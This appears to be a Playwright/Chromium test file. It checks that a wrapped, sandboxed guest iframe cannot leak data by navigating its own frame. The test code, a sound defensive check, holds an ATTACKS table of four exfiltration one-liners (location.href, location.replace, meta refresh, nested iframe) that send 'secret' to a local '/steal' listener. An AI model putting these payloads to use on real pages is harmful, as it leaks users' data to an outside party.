// Real Chromium: a customized guest must not send data out by navigating its
// own frame. The host is the shipped FrameConnection, the guest the shipped
// connectToPage; the listener is a plain local HTTP server.
import { afterAll, beforeAll, expect, test } from 'bun:test'
import { existsSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { homedir } from 'node:os'
import { join } from 'node:path'
import * as esbuild from 'esbuild'
import { chromium } from 'playwright-core'
import type { Browser } from 'playwright-core'
import { hostedAppDocument } from '@/lib/blocks/hosted-app'
import { wrapGuestDocument } from './guest-wrapper'

const CHROME = join(
  homedir(),
  '.cache/ms-playwright/chromium-1248/chrome-linux64/chrome',
)
const available = existsSync(CHROME)

const requests: string[] = []
let origin = ''
let hostScript = ''
let browser: Browser | undefined
const server = createServer((request, response) => {
  if (request.url?.startsWith('/steal')) requests.push(request.url)
  response.setHeader('content-type', 'text/html')
  response.end(
    request.url === '/' ? `<!doctype html><body></body>` : 'received',
  )
})

beforeAll(async () => {
  if (!available) return
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  const built = await esbuild.build({
    stdin: {
      contents: `
        import { FrameConnection, openFrame } from '@/lib/blocks/executor'
        globalThis.mount = (html) => {
          const frame = document.createElement('iframe')
          openFrame(frame, true)
          globalThis.state = { connected: false, lost: '' }
          const connection = new FrameConnection(frame, {}, () => {
            globalThis.state.lost = 'navigated'
          })
          connection.connected.then(
            () => { globalThis.state.connected = true },
            (error) => { globalThis.state.lost = error.message },
          )
          frame.src = URL.createObjectURL(new Blob([html], { type: 'text/html' }))
          document.body.append(frame)
        }`,
      resolveDir: process.cwd(),
      loader: 'ts',
    },
    bundle: true,
    write: false,
    format: 'iife',
    platform: 'browser',
    tsconfig: 'tsconfig.json',
    logLevel: 'silent',
  })
  hostScript = built.outputFiles[0]!.text
  browser = await chromium.launch({
    executablePath: CHROME,
    args: ['--no-sandbox'],
  })
}, 60_000)

afterAll(async () => {
  await browser?.close()
  server.close()
})

async function run(wrap: (page: string) => string, attack: string) {
  requests.length = 0
  const guest = await hostedAppDocument(
    `<p id="ready">guest</p><script>
      theorem.ready.then(() => { setTimeout(() => { ${attack} }, 50) })
    </script>`,
    esbuild,
    { net: [] },
  )
  const page = await browser!.newPage()
  await page.goto(`${origin}/`)
  await page.addScriptTag({ content: hostScript })
  await page.evaluate(
    (html) =>
      (globalThis as unknown as { mount: (h: string) => void }).mount(html),
    wrap(guest),
  )
  await page.waitForTimeout(1500)
  const state = await page.evaluate(
    () =>
      (globalThis as unknown as { state: { connected: boolean; lost: string } })
        .state,
  )
  await page.close()
  return { state, requests: [...requests] }
}

const ATTACKS = {
  'location.href': () => `location.href = '${origin}/steal?d=secret'`,
  'location.replace': () => `location.replace('${origin}/steal?d=secret')`,
  'meta refresh': () =>
    `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${origin}/steal?d=secret">')`,
  'a nested frame': () =>
    `const f = document.createElement('iframe'); f.src = '${origin}/steal?d=secret'; document.body.append(f)`,
}

test.skipIf(!available)(
  'positive control: an unwrapped guest reaches the listener',
  async () => {
    const result = await run((page) => page, ATTACKS['location.href']())
    expect(result.state.connected).toBe(true)
    expect(result.requests).toEqual(['/steal?d=secret'])
  },
  60_000,
)

test.skipIf(!available).each(Object.keys(ATTACKS))(
  'a wrapped guest connects, and %s sends nothing',
  async (name) => {
    const result = await run(
      wrapGuestDocument,
      ATTACKS[name as keyof typeof ATTACKS](),
    )
    expect(result.state.connected).toBe(true)
    expect(result.requests).toEqual([])
    // A refused navigation drops the connection, so the person is told.
    if (name !== 'a nested frame') expect(result.state.lost).toBe('navigated')
  },
  60_000,
)
